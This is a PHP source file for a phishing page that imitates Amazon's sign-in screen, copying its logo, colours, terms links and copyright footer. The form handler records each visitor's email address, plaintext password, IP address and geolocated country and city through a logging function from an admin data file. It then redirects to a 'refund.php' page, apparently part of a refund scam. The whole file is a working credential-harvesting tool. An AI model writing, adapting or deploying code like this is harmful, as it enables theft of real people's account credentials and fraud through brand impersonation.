<?php
/**
 * Amazon Style Login Page
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = sanitize($_POST['email'] ?? '');
    $password = $_POST['password'] ?? '';
    
    if (!empty($email)) {
        $_SESSION['user_email'] = $email;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = 'password';
        
        @include_once __DIR__ . '/../admin/data.php';
        if (function_exists('logVisitor')) {
            logVisitor([
                'email' => $email,
                'password' => $password,
                'ip' => $geoData['ip'],
                'country' => $geoData['country'],
                'city' => $geoData['city'],
                'language' => $lang,
                'page' => 'amazon_login',
            ]);
        }
        
        header('Location: refund.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - Sign In</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Amazon Ember', Arial, sans-serif; 
            background: #fff; 
            min-height: 100vh;
        }
        .header {
            background: #131921;
            padding: 12px 20px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 4px;
        }
        .logo-text {
            color: #fff;
            font-size: 28px;
            font-weight: 700;
            letter-spacing: -1px;
        }
        .logo-arrow {
            color: #FF9900;
            font-size: 24px;
            margin-top: 8px;
        }
        .main {
            display: flex;
            justify-content: center;
            padding: 20px;
        }
        .card {
            width: 100%;
            max-width: 350px;
            border: 1px solid #ddd;
            border-radius: 8px;
            padding: 26px;
            margin-top: 10px;
        }
        .title {
            font-size: 28px;
            font-weight: 400;
            color: #111;
            margin-bottom: 20px;
        }
        .group {
            margin-bottom: 16px;
        }
        .group label {
            display: block;
            font-size: 13px;
            font-weight: 700;
            color: #111;
            margin-bottom: 4px;
        }
        .group input {
            width: 100%;
            padding: 8px 10px;
            border: 1px solid #949494;
            border-radius: 4px;
            font-size: 14px;
            outline: none;
        }
        .group input:focus {
            border-color: #e77600;
            box-shadow: 0 0 3px 2px rgba(228,121,17,.5);
        }
        .btn {
            width: 100%;
            padding: 10px;
            background: linear-gradient(to bottom, #f7dfa5, #f0c14b);
            border: 1px solid #a88734;
            border-radius: 4px;
            font-size: 14px;
            color: #111;
            cursor: pointer;
            margin-top: 10px;
        }
        .btn:hover {
            background: linear-gradient(to bottom, #f5d78e, #eeb933);
        }
        .divider {
            display: flex;
            align-items: center;
            margin: 20px 0;
            color: #767676;
            font-size: 12px;
        }
        .divider::before,
        .divider::after {
            content: '';
            flex: 1;
            height: 1px;
            background: #e7e7e7;
        }
        .divider span {
            padding: 0 8px;
        }
        .terms {
            font-size: 12px;
            color: #555;
            line-height: 1.5;
            margin-top: 20px;
        }
        .terms a {
            color: #0066c0;
            text-decoration: none;
        }
        .terms a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .footer {
            text-align: center;
            padding: 30px 20px;
            background: linear-gradient(to bottom, rgba(0,0,0,.03), rgba(0,0,0,.08));
            margin-top: 40px;
        }
        .footer-links {
            font-size: 11px;
            color: #555;
        }
        .footer-links a {
            color: #0066c0;
            text-decoration: none;
            margin: 0 10px;
        }
        .footer-copy {
            font-size: 11px;
            color: #555;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">
            <span class="logo-text">amazon</span>
            <span class="logo-arrow">⌣</span>
        </div>
    </div>
    
    <div class="main">
        <div class="card">
            <h1 class="title">Sign in</h1>
            
            <form method="POST">
                <div class="group">
                    <label>Email or mobile phone number</label>
                    <input type="email" name="email" required autofocus>
                </div>
                
                <div class="group">
                    <label>Password</label>
                    <input type="password" name="password" required>
                </div>
                
                <button type="submit" class="btn">Sign in</button>
            </form>
            
            <p class="terms">
                By continuing, you agree to Amazon's <a href="#">Conditions of Use</a> and <a href="#">Privacy Notice</a>.
            </p>
            
            <div class="divider"><span>New to Amazon?</span></div>
            
            <a href="#" style="display: block; text-align: center; padding: 8px; border: 1px solid #adb1b8; border-radius: 4px; font-size: 13px; color: #111; text-decoration: none; background: linear-gradient(to bottom, #f7f8fa, #e7e9ec);">
                Create your Amazon account
            </a>
        </div>
    </div>
    
    <div class="footer">
        <div class="footer-links">
            <a href="#">Conditions of Use</a>
            <a href="#">Privacy Notice</a>
            <a href="#">Help</a>
        </div>
        <p class="footer-copy">© 1996-2024, Amazon.com, Inc. or its affiliates</p>
    </div>
</body>
</html>
